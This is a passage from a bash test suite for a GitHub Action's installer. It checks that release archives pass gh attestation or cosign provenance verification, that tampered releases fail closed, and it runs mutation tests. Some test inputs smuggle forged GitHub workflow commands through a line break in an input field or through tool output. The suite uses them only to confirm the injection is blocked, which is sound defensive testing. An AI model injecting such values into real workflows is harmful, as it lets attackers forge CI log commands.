# can replace the release's assets can replace both. From v0.2.0 on, the
# archive's build-provenance attestation (gh) or checksums.txt's cosign
# bundle (cosign) must be the release workflow's at that tag (#244).
run install "$work/stub-curl:"
expect "a release's attestation is verified with gh" 0 "provenance OK: $asset (v9.9.9) was built by abd-ulbasit/upgradescope/.github/workflows/release.yml at refs/tags/v9.9.9 (gh attestation verify)"
has "gh verifies the archive, pinned to the release workflow and the tag, on a GitHub-hosted runner" "$work/calls" \
  "gh attestation verify $tmp/upgradescope-dl."
has "gh pins the signer workflow and the source ref" "$work/calls" \
  "--repo abd-ulbasit/upgradescope --signer-workflow abd-ulbasit/upgradescope/.github/workflows/release.yml --source-ref refs/tags/v9.9.9 --deny-self-hosted-runners"
if grep -q '^::warning' "$work/out"; then fail "a verified install does not warn" "$work/out"; else ok "a verified install does not warn"; fi
[ "$(grep -n 'sha256 OK' "$work/out" | cut -d: -f1)" -lt "$(grep -n 'provenance OK' "$work/out" | cut -d: -f1)" ] &&
  [ "$(grep -n 'provenance OK' "$work/out" | cut -d: -f1)" -lt "$(grep -n '^installed ' "$work/out" | cut -d: -f1)" ] &&
  ok "provenance is checked after the checksum and before the install" || fail "provenance is checked after the checksum and before the install" "$work/out"

# The #244 repro: an archive and a checksums.txt both replaced. The checksum
# matches; the attestation does not.
run install "$work/stub-curl:" INPUT_VERSION=v9.9.3
expect "a substituted archive with a matching checksums.txt fails provenance (gh)" 1 \
  "provenance check failed: gh attestation verify found no attestation that abd-ulbasit/upgradescope/.github/workflows/release.yml built $asset at refs/tags/v9.9.3"
has "the substituted archive's checksum still matched" "$work/out" "sha256 OK: $asset (v9.9.3)"
installed_nothing && ok "a substituted archive is not installed (no binary, no GITHUB_PATH)" || fail "a substituted archive is not installed" "$work/out"
has "gh's output reaches the log" "$work/out" "| Verification failed: no matching attestations found"
has "gh's output is prefixed, so it cannot start a workflow command" "$work/out" "| ::warning title=FORGED::from gh"
run install "$work/stub-curl:" INPUT_VERSION=v9.9.1
expect "an attestation for another tag does not verify (the source ref is the tag)" 1 "provenance check failed"
installed_nothing && ok "an archive attested for another tag is not installed" || fail "an archive attested for another tag is not installed" "$work/out"

# Without gh, cosign verifies checksums.txt's bundle; the archive is pinned
# to checksums.txt by its sha256.
verifier="$work/stub-cosign:" run install "$work/stub-curl:"
expect "without gh, cosign verifies checksums.txt's signature" 0 "provenance OK: checksums.txt (v9.9.9) is signed by abd-ulbasit/upgradescope/.github/workflows/release.yml at refs/tags/v9.9.9 (cosign verify-blob), and $asset matches it"
has "cosign checks the release workflow's identity at the tag" "$work/calls" \
  "--certificate-identity https://github.com/abd-ulbasit/upgradescope/.github/workflows/release.yml@refs/tags/v9.9.9 --certificate-oidc-issuer https://token.actions.githubusercontent.com"
has "the bundle comes from the same release" "$work/calls" "curl $releases/download/v9.9.9/checksums.txt.sigstore.json"
verifier="$work/stub-cosign:" run install "$work/stub-curl:" INPUT_VERSION=v9.9.3
expect "a substituted archive with a matching checksums.txt fails provenance (cosign)" 1 \
  "provenance check failed: checksums.txt for v9.9.3 is not signed by abd-ulbasit/upgradescope/.github/workflows/release.yml at refs/tags/v9.9.3"
installed_nothing && ok "cosign: a substituted archive is not installed" || fail "cosign: a substituted archive is not installed" "$work/out"
has "cosign's output is prefixed, so it cannot start a workflow command" "$work/out" "| ::error title=FORGED::from cosign"
verifier="$work/stub-cosign:" run install "$work/stub-curl:" INPUT_VERSION=v9.8.0
expect "a release without its bundle fails provenance (cosign)" 1 "cannot download checksums.txt.sigstore.json for v9.8.0"
installed_nothing && ok "no bundle: nothing installed" || fail "no bundle: nothing installed" "$work/out"
verifier="$work/stub-cosign:" run install "$work/stub-curl:" INPUT_VERSION=v9.9.1
expect "cosign: a release verifies at its own tag" 0 "provenance OK: checksums.txt (v9.9.1)"

# A gh too old for the call is not a verifier (self-hosted runners): cosign
# verifies when it is on PATH, else the step fails and says what to install.
# "Too old" is found by asking gh (`gh attestation verify --help` must list
# every flag the call passes), never by matching an error: a gh from before
# `attestation` (before 2.49) has no such command, and a gh from 2.49 to 2.67
# has it but not --source-ref (cli/cli#10308, first in 2.68.0), so the call
# would fail as "unknown flag", which is not a replaced asset. Nothing from
# the old gh is relayed unprefixed.
for old in STUB_GH_OLD STUB_GH_NOSOURCEREF; do
  case $old in
    STUB_GH_OLD) what="a gh without attestation (before 2.49)" ;;
    *) what="a gh without --source-ref (2.49 to 2.67)" ;;
  esac
  verifier="$work/stub-gh:$work/stub-cosign:" run install "$work/stub-curl:" "$old=1"
  expect "$what falls back to cosign" 0 "provenance OK: checksums.txt (v9.9.9) is signed by abd-ulbasit/upgradescope/.github/workflows/release.yml at refs/tags/v9.9.9 (cosign verify-blob)"
  has "$what: the too-old gh is named" "$work/out" "the gh on PATH is too old to verify provenance (gh 2.68 or later is needed): verifying with cosign instead"
  hasnt "$what: no replaced-asset error" "$work/out" "replaced release asset"
  [ "$(grep -c '^gh ' "$work/calls")" = 1 ] && has "$what: gh is only asked for its --help, once" "$work/calls" "gh attestation verify --help" ||
    fail "$what: gh is called once, for --help only" "$work/calls"
  has "$what: cosign was called" "$work/calls" "cosign verify-blob"
  hasnt "$what: nothing from it reaches the log" "$work/out" "FORGED"
  [ -x "$tmp/upgradescope-bin/upgradescope" ] && ok "$what: the release is installed through cosign" || fail "$what: the release is installed through cosign" "$work/out"
  verifier="$work/stub-gh:$work/stub-cosign:" run install "$work/stub-curl:" "$old=1" INPUT_VERSION=v9.9.3
  expect "$what still fails a substituted release through cosign" 1 "provenance check failed: checksums.txt for v9.9.3 is not signed by"
  installed_nothing && ok "$what, cosign: a substituted archive is not installed" || fail "$what, cosign: a substituted archive is not installed" "$work/out"
  verifier="$work/stub-gh:" run install "$work/stub-curl:" "$old=1"
  expect "$what without cosign fails, saying gh 2.68 or later (or cosign) is needed" 1 \
    "gh 2.68 or later (or cosign) is needed to verify provenance"
  has "$what, no cosign: the failure names the asset and the tag" "$work/out" "to verify $asset (v9.9.9); nothing was installed"
  has "$what, no cosign: the failure says how to opt out" "$work/out" "or set verify-provenance: false to install on the checksum alone"
  hasnt "$what, no cosign: not reported as a replaced asset" "$work/out" "replaced release asset"
  hasnt "$what, no cosign: not reported as a missing attestation" "$work/out" "found no attestation"
  [ "$(grep -c '^::' "$work/out")" = 1 ] && ok "$what, no cosign: one error" || fail "$what, no cosign: one error" "$work/out"
  installed_nothing && ok "$what, no cosign: nothing installed" || fail "$what, no cosign: nothing installed" "$work/out"
  # With verify-provenance: false nothing needs a verifier.
  verifier="$work/stub-gh:" run install "$work/stub-curl:" "$old=1" INPUT_VERIFY_PROVENANCE=false
  expect "$what is not asked about with verify-provenance: false" 0 "installed upgradescope v9.9.9 from"
  hasnt "$what: verify-provenance: false runs no gh" "$work/calls" "gh "
done
# gh 2.104.0 and later list a boolean flag with its values
# (`--deny-self-hosted-runners[=true|false]`): still the flag, so gh verifies.
verifier="$work/stub-gh:" run install "$work/stub-curl:" STUB_GH_BOOLVALUES=1
expect "a gh that lists a boolean flag with its values verifies with gh" 0 "provenance OK: $asset (v9.9.9) was built by abd-ulbasit/upgradescope/.github/workflows/release.yml at refs/tags/v9.9.9 (gh attestation verify)"
# A new gh (2.68 or later) verifies with gh, and cosign is not touched even
# when it is on PATH.
verifier="$work/stub-gh:$work/stub-cosign:" run install "$work/stub-curl:"
expect "a gh with --source-ref verifies with gh" 0 "provenance OK: $asset (v9.9.9) was built by abd-ulbasit/upgradescope/.github/workflows/release.yml at refs/tags/v9.9.9 (gh attestation verify)"
has "a new gh is asked for its --help once, first" "$work/calls" "gh attestation verify --help"
[ "$(grep -c '^gh attestation verify --help' "$work/calls")" = 1 ] && ok "gh --help is run once" || fail "gh --help is run once" "$work/calls"
hasnt "a new gh does not call cosign" "$work/calls" "cosign"
hasnt "a new gh warns of nothing" "$work/out" "too old"
verifier="$work/stub-gh:$work/stub-cosign:" run install "$work/stub-curl:" INPUT_VERSION=v9.9.3
expect "a new gh that rejects an archive fails it, and cosign is not a second chance" 1 "provenance check failed: gh attestation verify found no attestation"
hasnt "...cosign is not called after gh rejected it" "$work/calls" "cosign"
# The capability probe, on its own: a flag is listed or it is not. A flag
# that only starts like another (--source-digest) does not stand in for
# --source-ref, and one named only in prose does not count.
eval "$(sed -n '/^gh_can_verify() {$/,/^}$/p' action/run.sh)"
canverify() { # canverify <name> <want: yes|no> <help text>
  local got=no gh_help=$3
  gh() { printf '%s\n' "$gh_help"; }
  if gh_can_verify; then got=yes; fi
  unset -f gh
  if [ "$got" = "$2" ]; then ok "gh_can_verify: $1"; else fail "gh_can_verify: $1 (got $got, want $2)"; fi
}
all_flags="Flags:
      --deny-self-hosted-runners  Fail verification
  -R, --repo string               Repository
      --signer-workflow string    Workflow
      --source-ref string         Ref"
canverify "every flag listed" yes "$all_flags"
canverify "--source-ref missing (gh 2.49 to 2.67)" no "${all_flags/--source-ref/--source-digest}"
canverify "--signer-workflow missing" no "${all_flags/--signer-workflow/--signer-repo}"
canverify "--deny-self-hosted-runners missing" no "${all_flags/--deny-self-hosted-runners/--deny-nothing}"
canverify "--repo missing" no "${all_flags/--repo/--repository}"
canverify "a flag only in prose" no "${all_flags/--source-ref string         Ref/Ref}
Use --source-ref soon"
canverify "an unknown command" no 'unknown command "attestation" for "gh"'

# The minimum gh is one number (run.sh's gh_min, read from cli/cli's source
# at the release tags: --source-ref first ships in 2.68.0), and everything
# about the Action that names a gh version names it: its files, the CI-gate
# page and the ledger's Action rows (AC-). The release docs' own commands
# name a higher one (IR-28; hack/release-footer_test.sh).
gh_min=$(sed -n 's/^gh_min=//p' action/run.sh)
for f in action.yml action/action.yml action/README.md docs/getting-started/ci-gate.md 'docs/claims.md AC- rows'; do
  if [ "$f" = 'docs/claims.md AC- rows' ]; then src=$(grep -E '^\| AC-' docs/claims.md); else src=$(cat "$f"); fi
  found=$(grep -oE 'gh 2\.[0-9]+' <<<"$src" | sort -u | tr '\n' ',' || true)
  if [ "$gh_min" = 2.68 ] && [ "$found" = "gh $gh_min," ]; then ok "$f names gh $gh_min as the minimum, and no other"; else
    fail "$f names gh versions '${found:-none}', want exactly 'gh $gh_min' (gh_min=$gh_min)"
  fi
done

# No verifier: fail, and say how to opt out.
verifier= run install "$work/stub-curl:"
expect "no gh and no cosign fails the step" 1 "verify-provenance is true, but neither gh nor cosign is on PATH to verify $asset (v9.9.9)"
has "...saying gh $gh_min or later (or cosign) is needed" "$work/out" "gh $gh_min or later (or cosign) is needed to verify provenance"
has "the failure says how to opt out" "$work/out" "or set verify-provenance: false to install on the checksum alone"
installed_nothing && ok "no verifier: nothing installed" || fail "no verifier: nothing installed" "$work/out"

# verify-provenance: false: the checksum alone, with a warning, even for a
# substituted release (what false means).
verifier= run install "$work/stub-curl:" INPUT_VERIFY_PROVENANCE=false
expect "verify-provenance: false installs on the checksum, with a warning" 0 \
  "::warning::verify-provenance is false: $asset (v9.9.9) is checked only against checksums.txt from the same release"
has "verify-provenance: false still installs" "$rt/path" "$tmp/upgradescope-bin"
hasnt "verify-provenance: false runs no verifier" "$work/calls" "attestation"
run install "$work/stub-curl:" INPUT_VERIFY_PROVENANCE=false INPUT_VERSION=v9.9.3
expect "verify-provenance: false does not catch a substituted release" 0 "installed upgradescope v9.9.3 (substituted)"
run install "$work/stub-curl:" INPUT_VERIFY_PROVENANCE=true
expect "verify-provenance: true verifies" 0 "provenance OK: $asset (v9.9.9)"
run install "$work/stub-curl:" INPUT_VERIFY_PROVENANCE=yes
expect "verify-provenance takes only true or false" 1 "invalid verify-provenance 'yes' (want true or false)"
hasnt "an invalid verify-provenance downloads nothing" "$work/calls" curl
run install "$work/stub-curl:" INPUT_VERIFY_PROVENANCE=$'true\n::warning title=FORGED::x'
if [ "$code" = 1 ] && [ "$(grep -c '^::' "$work/out")" = 1 ] && grep -qF '%0A::warning' "$work/out"; then
  ok "a line break in verify-provenance cannot start a workflow command"
else fail "a line break in verify-provenance cannot start a workflow command" "$work/out"; fi

# The releases from before provenance are v0.1.0 and v0.1.1, by name (their
# archives have no attestation): the checksum, a warning, and no verifier
# run. Every other tag is verified, whatever its version (#244, S2):
# v0.2.0-rc.1 (a tag never published as a release) and v0.1.2 (numerically
# among v0.1.x) without provenance fail closed.
for t in v0.1.0 v0.1.1; do
  verifier= run install "$work/stub-curl:" INPUT_VERSION=$t
  expect "$t, from before provenance, installs on the checksum" 0 "installed upgradescope $t from"
  has "$t warns that only the checksum is checked" "$work/out" \
    "::warning::$t predates provenance (v0.1.0 and v0.1.1 publish none; every other release is verified): $asset ($t) is checked only against checksums.txt from the same release"
  [ "$(grep -c '^::warning' "$work/out")" = 1 ] && ok "$t warns once" || fail "$t warns once" "$work/out"
done
hasnt "a release from before provenance runs no verifier" "$work/calls" "attestation"
for t in v0.2.0-rc.1 v0.1.2; do
  run install "$work/stub-curl:" INPUT_VERSION=$t
  expect "$t, not on the pre-provenance list, without provenance fails closed" 1 \
    "provenance check failed: gh attestation verify found no attestation that abd-ulbasit/upgradescope/.github/workflows/release.yml built $asset at refs/tags/$t"
  installed_nothing && ok "$t without provenance is not installed" || fail "$t without provenance is not installed" "$work/out"
done
run install "$work/stub-curl:" INPUT_VERSION=v0.2.0-rc.2
expect "v0.2.0-rc.2, the first release with attestations, is verified" 0 \
  "provenance OK: $asset (v0.2.0-rc.2) was built by abd-ulbasit/upgradescope/.github/workflows/release.yml at refs/tags/v0.2.0-rc.2"
has "v0.2.0-rc.2 is verified at its own tag" "$work/calls" "--source-ref refs/tags/v0.2.0-rc.2 --deny-self-hosted-runners"
hasnt "a verified v0.2.0-rc.2 does not warn" "$work/out" "::warning"
run install "$work/stub-curl:" INPUT_VERSION=v0.2.0-rc.10
expect "v0.2.0-rc.10 (numerically after rc.2) is verified" 0 "provenance OK: $asset (v0.2.0-rc.10)"
verifier="$work/stub-cosign:" run install "$work/stub-curl:" INPUT_VERSION=v0.2.0-rc.2
expect "v0.2.0-rc.2 is verified with cosign without gh" 0 "provenance OK: checksums.txt (v0.2.0-rc.2) is signed by"

# CI's action job proves provenance on the real v0.2.0-rc.2 with a gh spy
# and a check of the spy's log, both scripts in ci.yml. They cannot run
# offline for real, so run them here: the spy step's script as written, in
# front of the stub gh; run.sh through it; then the check's script against
# the log it recorded. The action asks gh for `attestation verify --help`
# once and then runs one verify, so the log has exactly those two lines
# (a check that counted one line failed CI on both runners, and nothing
# here saw it).
ci_step() { # ci_step <step name>: that step's run: script from ci.yml
  awk -v name="$1" '
    $0 == "      - name: " name { on = 1; next }
    on && /^        run: \|$/ { run = 1; next }
    on && !run && /^      - / { exit }
    run && /^          / { sub(/^          /, ""); print; next }
    run && /^$/ { print ""; next }
    run { exit }' "$ci"
}
sim="$work/ci-sim"
mkdir -p "$sim"
ci_step "record the gh calls of the next step" >"$sim/spy.sh"
ci_step "v0.2.0-rc.2 verified with gh attestation verify" >"$sim/check.sh"
if [ -s "$sim/spy.sh" ] && [ -s "$sim/check.sh" ]; then ok "ci.yml's gh spy and its check are found"; else
  fail "ci.yml's gh spy ('record the gh calls of the next step') and its check ('v0.2.0-rc.2 verified with gh attestation verify') are found"
fi
# ci_check <log>: the check's script, with RUNNER_TEMP at a fresh job's
# directory holding <log> as gh-calls.log; its exit status.
ci_check() {
  local c=0
  mkdir -p "$sim/job"
  cp "$1" "$sim/job/gh-calls.log"
  env -i PATH="$PATH" RUNNER_TEMP="$sim/job" bash "$sim/check.sh" >"$work/out" 2>&1 || c=$?
  return $c
}
rm -rf "$sim/job"
mkdir -p "$sim/job" && : >"$sim/job/path"
env -i PATH="$work/stub-gh:$work/sys" RUNNER_TEMP="$sim/job" GITHUB_PATH="$sim/job/path" bash "$sim/spy.sh" >"$work/out" 2>&1 || fail "ci.yml's gh spy step runs" "$work/out"
tmp="$sim/job"
same_job=1 verifier="$sim/job/gh-spy:$work/stub-gh:" run install "$work/stub-curl:" INPUT_VERSION=v0.2.0-rc.2
unset same_job
expect "the action installs v0.2.0-rc.2 through ci.yml's gh spy" 0 "provenance OK: $asset (v0.2.0-rc.2) was built by"
if [ "$(wc -l <"$sim/job/gh-calls.log" | tr -d ' ')" = 2 ] &&
  [ "$(sed -n 1p "$sim/job/gh-calls.log")" = "rc=0 gh attestation verify --help" ] &&
  [[ "$(sed -n 2p "$sim/job/gh-calls.log")" == "rc=0 gh attestation verify $sim/job/upgradescope-dl."*"/$asset --repo abd-ulbasit/upgradescope --signer-workflow abd-ulbasit/upgradescope/.github/workflows/release.yml --source-ref refs/tags/v0.2.0-rc.2 --deny-self-hosted-runners" ]]; then
  ok "the spy records the --help probe, then one verify"
else
  fail "the spy records the --help probe, then one verify" "$sim/job/gh-calls.log"
fi
if ci_check "$sim/job/gh-calls.log"; then ok "ci.yml's check accepts the gh calls the action makes"; else
  fail "ci.yml's check accepts the gh calls the action makes" "$work/out"
fi
# The check must also refuse what is wrong. v/h/f: the lines of that log.
v=$(sed -n 2p "$sim/job/gh-calls.log")
h="rc=0 gh attestation verify --help"
ci_refuses() { # ci_refuses <name> <log text>
  printf '%s' "$2" >"$sim/bad.log"
  if ci_check "$sim/bad.log"; then fail "ci.yml's check refuses $1" "$sim/bad.log"; else ok "ci.yml's check refuses $1"; fi
}
ci_refuses "a log with no --help probe (the verify alone)" "$v
"
ci_refuses "a verify followed by the --help" "$v
$h
"
ci_refuses "a failed --help" "rc=1 gh attestation verify --help
$v
"
ci_refuses "a second verify" "$h
$v
$v
"
ci_refuses "a verify that failed" "$h
rc=1${v#rc=0}
"
ci_refuses "a verify for another tag" "$h
${v/v0.2.0-rc.2/v0.2.0-rc.1}
"
ci_refuses "a verify without --deny-self-hosted-runners" "$h
${v% --deny-self-hosted-runners}
"
ci_refuses "no log lines" ""
# The SHA cases above install rc.2 as published; from here on it is tampered.
tamper v0.2.0-rc.2
run install "$work/stub-curl:" INPUT_VERSION=v0.2.0-rc.2
expect "a tampered v0.2.0-rc.2 fails closed (gh)" 1 \
  "provenance check failed: gh attestation verify found no attestation that abd-ulbasit/upgradescope/.github/workflows/release.yml built $asset at refs/tags/v0.2.0-rc.2"
has "the tampered rc.2's checksum still matched" "$work/out" "sha256 OK: $asset (v0.2.0-rc.2)"
installed_nothing && ok "a tampered v0.2.0-rc.2 is not installed" || fail "a tampered v0.2.0-rc.2 is not installed" "$work/out"
verifier="$work/stub-cosign:" run install "$work/stub-curl:" INPUT_VERSION=v0.2.0-rc.2
expect "a tampered v0.2.0-rc.2 fails closed (cosign)" 1 "provenance check failed: checksums.txt for v0.2.0-rc.2 is not signed by"
installed_nothing && ok "cosign: a tampered v0.2.0-rc.2 is not installed" || fail "cosign: a tampered v0.2.0-rc.2 is not installed" "$work/out"

# A prerelease suffix that is not -rc.N, which a version comparator cannot
# order (it read v0.2.0-beta as before v0.2.0-rc.2), and a v0.1.1 with a
# suffix, are not the pre-provenance releases: verified, and a tampered one
# fails closed, as version and as latest.
run install "$work/stub-curl:" INPUT_VERSION=v0.2.0-beta
expect "v0.2.0-beta, a suffix that is not -rc.N, is verified" 0 \
  "provenance OK: $asset (v0.2.0-beta) was built by abd-ulbasit/upgradescope/.github/workflows/release.yml at refs/tags/v0.2.0-beta"
for t in v0.2.0-beta v0.2.0-rc.2a v0.1.1-hotfix; do
  tamper "$t"
  run install "$work/stub-curl:" INPUT_VERSION=$t
  expect "a tampered $t fails closed" 1 \
    "provenance check failed: gh attestation verify found no attestation that abd-ulbasit/upgradescope/.github/workflows/release.yml built $asset at refs/tags/$t"
  installed_nothing && ok "a tampered $t is not installed" || fail "a tampered $t is not installed" "$work/out"
done
run install "$work/stub-curl:" INPUT_VERSION=latest STUB_LATEST=v0.1.1-hotfix
expect "latest at a tampered v0.1.1-hotfix fails closed" 1 "provenance check failed: gh attestation verify found no attestation"
installed_nothing && ok "latest at a tampered v0.1.1-hotfix is not installed" || fail "latest at a tampered v0.1.1-hotfix is not installed" "$work/out"

# pre_provenance, on its own: exactly v0.1.0 and v0.1.1, nothing that only
# starts or ends like them, and no pattern.
eval "$(sed -n '/^pre_provenance() {$/,/^}$/p' action/run.sh)"
prepro() { # prepro <tag> <want: yes|no>
  local got=no
  if pre_provenance "$1"; then got=yes; fi
  if [ "$got" = "$2" ]; then ok "pre_provenance $(printf %q "$1"): $2"; else fail "pre_provenance $(printf %q "$1"): got $got, want $2"; fi
}
prepro v0.1.0 yes
prepro v0.1.1 yes
for t in v0.1.2 v0.1.10 v0.0.9 v0.1 v0.1.1-rc.1 v0.1.1-hotfix v0.1.0-beta v0.2.0-rc.1 v0.2.0-rc.2 v0.2.0-beta v0.2.0-rc.2a \
  v0.2.0 0.1.1 V0.1.1 xv0.1.1 'v0.1.1 ' ' v0.1.1' "v0.1.1$nl" 'v0.1.?' 'v0.1.*' '*' ''; do
  prepro "$t" no
done

# Latest moved back: v0.2.0 is GitHub's latest, so a latest that is v0.1.0 or
# v0.1.1 means it was moved back (tampering or an accident). It fails from
# every ref (a release tag, a branch, a commit SHA, another repository's
# ref, no ref), before it downloads anything, and never falls back to go
# install. verify-provenance: false installs it on the checksum alone, with
# its warnings. An explicit version: v0.1.1 is another path (above).
for ref in "" v0.2.0-rc.1 v0.2.0-rc.2 v0.2.0 v9.9.9 v0.1.1 main v0 "$sha_none"; do
  for latest in v0.1.0 v0.1.1; do
    for vs in latest ""; do
      # An unset version at a release tag ref is that tag, not latest.
      [[ -z $vs && $ref =~ ^v[0-9]+\.[0-9]+\.[0-9]+ ]] && continue
      run install "$work/stub-curl:$work/stub-go:" INPUT_VERSION=$vs "$own" ACTION_REF=$ref STUB_LATEST=$latest
      expect "${vs:-an unset version}, resolving to latest v0.1.x ($latest), fails at the action ref '${ref:-none}'" 1 \
        "version latest is $latest, which predates provenance and cannot be verified, but GitHub's latest is v0.2.0 or newer and every release from v0.2.0 on publishes provenance: GitHub's latest was moved back (by tampering or by accident); nothing was installed"
      has "...and says how to pin or opt out ($latest, '${ref:-none}')" "$work/out" \
        "Set version: to a release such as v0.2.0, or verify-provenance: false to install $latest on the checksum alone"
      hasnt "...downloads nothing ($latest, '${ref:-none}')" "$work/calls" "$releases/download/"
      hasnt "...never runs go install ($latest, '${ref:-none}')" "$work/calls" "go "
      installed_nothing && ok "...installs nothing ($latest, '${ref:-none}')" || fail "...installs nothing ($latest, '${ref:-none}')" "$work/out"
    done
  done
done
run install "$work/stub-curl:$work/stub-go:" INPUT_VERSION=latest ACTION_REPOSITORY=other/wrapper ACTION_REF=v9.9.9 STUB_LATEST=v0.1.1
expect "latest moved back fails at another repository's release ref too" 1 "version latest is v0.1.1, which predates provenance"
run install "$work/stub-curl:$work/stub-go:" INPUT_VERSION=latest STUB_LATEST=v0.1.1 INPUT_VERIFY_PROVENANCE=false
expect "latest moved back installs with verify-provenance: false, with no ref" 0 "installed upgradescope v0.1.1 from"
run install "$work/stub-curl:" INPUT_VERSION=latest "$own" ACTION_REF=v9.9.9 STUB_LATEST=v0.1.1 INPUT_VERIFY_PROVENANCE=false
expect "latest moved back installs with verify-provenance: false at a release ref" 0 "installed upgradescope v0.1.1 from"
has "latest moved back with verify-provenance: false warns that it is older" "$work/out" \
  "::warning::version latest is v0.1.1, older than this action's own release v9.9.9"
has "latest moved back with verify-provenance: false warns that it is unverified" "$work/out" "::warning::verify-provenance is false"
# The moved-back latest is a 'latest' only: an explicit older tag keeps its
# documented path (installed on the checksum with a warning, above), and a
# latest that is v0.2.0 passes at a branch and at a commit SHA.
for ref in main "$sha_none"; do
  run install "$work/stub-curl:" INPUT_VERSION=latest "$own" ACTION_REF=$ref STUB_LATEST=v0.2.0
  expect "latest resolving to v0.2.0 installs at the action ref '$ref'" 0 "installed upgradescope v0.2.0 from $releases/download/v0.2.0/$asset"
  has "...after verifying its provenance ('$ref')" "$work/out" "provenance OK: $asset (v0.2.0)"
done
run install "$work/stub-curl:" INPUT_VERSION=v0.1.1 "$own" ACTION_REF=main
expect "an explicit v0.1.1 still installs on the checksum, with a warning, at a branch" 0 "::warning::v0.1.1 predates provenance"

# Mutants: each edit of action/run.sh below reopens a hole closed above, and
# the case named with it must catch it. Each case first passes on
# action/run.sh itself.
tampered_beta_fails() {
  run install "$work/stub-curl:" INPUT_VERSION=v0.2.0-beta
  [ "$code" = 1 ] && installed_nothing
}
tampered_hotfix_fails() {
  run install "$work/stub-curl:" INPUT_VERSION=v0.1.1-hotfix
  [ "$code" = 1 ] && installed_nothing
}
unattested_v012_fails() {
  run install "$work/stub-curl:" INPUT_VERSION=v0.1.2
  [ "$code" = 1 ] && installed_nothing
}
moved_back_fails() {
  run install "$work/stub-curl:" INPUT_VERSION=latest "$own" ACTION_REF=v0.2.0-rc.2 STUB_LATEST=v0.1.1
  [ "$code" = 1 ] && installed_nothing
}
moved_back_at_main_fails() {
  run install "$work/stub-curl:" INPUT_VERSION=latest "$own" ACTION_REF=main STUB_LATEST=v0.1.1
  [ "$code" = 1 ] && installed_nothing
}
moved_back_at_sha_fails() {
  run install "$work/stub-curl:" INPUT_VERSION=latest "$own" ACTION_REF=$sha_none STUB_LATEST=v0.1.1
  [ "$code" = 1 ] && installed_nothing
}
latest_v020_at_main_installs() {
  run install "$work/stub-curl:" INPUT_VERSION=latest "$own" ACTION_REF=main STUB_LATEST=v0.2.0
  [ "$code" = 0 ] && grep -qF "installed upgradescope v0.2.0 from" "$work/out"
}
moved_back_opt_out_installs() {
  run install "$work/stub-curl:" INPUT_VERSION=latest "$own" ACTION_REF=v9.9.9 STUB_LATEST=v0.1.1 INPUT_VERIFY_PROVENANCE=false
  [ "$code" = 0 ] && grep -qF "installed upgradescope v0.1.1 from" "$work/out"
}
pre_provenance_installs() {
  verifier= run install "$work/stub-curl:" INPUT_VERSION=v0.1.1
  [ "$code" = 0 ] && grep -qF "installed upgradescope v0.1.1 from" "$work/out"
}
# mutant <name> <case> <perl -pe script>
mutant() {
  if ! "$2"; then fail "mutant case $2 fails on action/run.sh itself" "$work/out"; return; fi
  perl -pe "$3" action/run.sh >"$work/mutant.sh"
  if cmp -s action/run.sh "$work/mutant.sh"; then fail "mutant '$1' changed nothing (its pattern no longer matches)"; return; fi
  # A mutant that does not parse would be caught for the wrong reason.
  if ! bash -n "$work/mutant.sh" 2>"$work/out"; then fail "mutant '$1' is not valid bash" "$work/out"; return; fi
  if script="$work/mutant.sh" "$2"; then fail "not caught by $2: $1" "$work/out"; else ok "caught by $2: $1"; fi
}
by_version='s/^  if pre_provenance "\$tag"; then$/  if release_older "\$tag" "\$provenance_since"; then/'
mutant "the pre-provenance check by version again (release_older against v0.2.0-rc.2)" tampered_beta_fails "$by_version"
mutant "the pre-provenance check by version again (release_older against v0.2.0-rc.2)" unattested_v012_fails "$by_version"
mutant "the pre-provenance check by version again (release_older against v0.2.0-rc.2)" tampered_hotfix_fails "$by_version"
mutant "the list matches v0.1.* by prefix" unattested_v012_fails 's/^    v0\.1\.0 \| v0\.1\.1\) return 0 ;;$/    v0.1.*) return 0 ;;/'
mutant "the list matches v0.1.1 by prefix" tampered_hotfix_fails 's/^    v0\.1\.0 \| v0\.1\.1\) return 0 ;;$/    v0.1.0* | v0.1.1*) return 0 ;;/'
mutant "the list is empty" pre_provenance_installs 's/^    v0\.1\.0 \| v0\.1\.1\) return 0 ;;$/    "") return 0 ;;/'
mutant "no moved-back check" moved_back_fails 's/^    if pre_provenance "\$tag" && /    if false \&\& /'
mutant "no moved-back check (a branch ref)" moved_back_at_main_fails 's/^    if pre_provenance "\$tag" && /    if false \&\& /'
mutant "the moved-back check only at a release tag ref (the old rule)" moved_back_at_main_fails \
  's/^    if pre_provenance "\$tag" && /    if [[ \$ref =~ \$release_tag ]] \&\& pre_provenance "\$tag" \&\& /'
mutant "the moved-back check only at a release tag ref (the old rule)" moved_back_at_sha_fails \
  's/^    if pre_provenance "\$tag" && /    if [[ \$ref =~ \$release_tag ]] \&\& pre_provenance "\$tag" \&\& /'
mutant "the moved-back check refuses every latest" latest_v020_at_main_installs 's/^    if pre_provenance "\$tag" && /    if true \&\& /'
mutant "the moved-back check ignores verify-provenance: false" moved_back_opt_out_installs \
  's/ && \[ "\$\{INPUT_VERIFY_PROVENANCE:-true\}" != false \]; then$/; then/ if /^    if pre_provenance "\$tag"/'

# release_older, the comparator behind newest and the latest-versus-ref
# checks (never the pre-provenance one), on its own: semver order, the core
# numerically, a candidate before its release, candidates by number (rc.10
# after rc.2).
eval "$(sed -n '/^release_older() {$/,/^}$/p' action/run.sh)"
older() { # older <a> <b> <want: yes|no>
  local got=no
  if release_older "$1" "$2"; then got=yes; fi
  if [ "$got" = "$3" ]; then ok "release_older $1 $2: $3"; else fail "release_older $1 $2: got $got, want $3"; fi
}
older v0.2.0-rc.1 v0.2.0-rc.2 yes
older v0.2.0-rc.2 v0.2.0-rc.2 no
older v0.2.0-rc.10 v0.2.0-rc.2 no
older v0.2.0-rc.2 v0.2.0-rc.10 yes
older v0.2.0 v0.2.0-rc.2 no
older v0.2.0-rc.2 v0.2.0 yes
older v0.1.1 v0.2.0-rc.2 yes
older v0.1.9 v0.2.0-rc.2 yes
older v0.2.1-rc.1 v0.2.0-rc.2 no
older v0.10.0 v0.9.9 no
older v0.9.9 v0.10.0 yes
older v1.0.0-rc.1 v0.2.0-rc.2 no
grep -qxF 'provenance_since=v0.2.0-rc.2' action/run.sh && ok "the first release with provenance is v0.2.0-rc.2" ||
  fail "the first release with provenance is not v0.2.0-rc.2"

# The install step passes github.token for gh; the scan step needs none.
for yml in action.yml action/action.yml; do
  if [ "$(grep -cxF '        GH_TOKEN: ${{ github.token }}' "$yml")" = 1 ] &&
